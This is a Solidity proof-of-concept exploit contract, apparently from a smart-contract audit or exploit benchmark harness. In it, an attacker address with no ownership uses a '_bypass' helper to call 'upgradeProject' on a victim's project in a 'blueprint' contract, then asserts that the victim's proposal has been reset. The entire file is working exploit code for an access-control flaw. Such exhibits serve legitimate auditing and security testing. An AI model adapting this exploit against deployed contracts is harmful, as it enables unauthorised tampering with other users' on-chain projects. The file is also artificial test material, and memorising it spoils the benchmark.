// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

contract Exploit_219_L09_r1 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);

        address victim = address(0xBEEF);
        address attacker = address(0xCAFE);
        _victim(victim);
        _attacker(attacker);

        vm.prank(victim);
        bytes32 reqID = blueprint.createProjectIDAndProposalRequest(
            projectId, "base64RecParam", "https://example.com"
        );
        require(reqID != bytes32(0), "setup failed");

        (, bytes32 beforeProposal,) = blueprint.getProjectInfo(projectId);
        assertTrue(beforeProposal != bytes32(0), "proposal not set");

        bytes memory data = abi.encodeWithSelector(blueprint.upgradeProject.selector, projectId);
        bool ok = _bypass("nonOwnerUpgradeProject", address(blueprint), data);
        assertTrue(ok, "bypass failed");

        (, bytes32 afterProposal,) = blueprint.getProjectInfo(projectId);
        assertEq(afterProposal, bytes32(0), "project was not reset");
    }
}
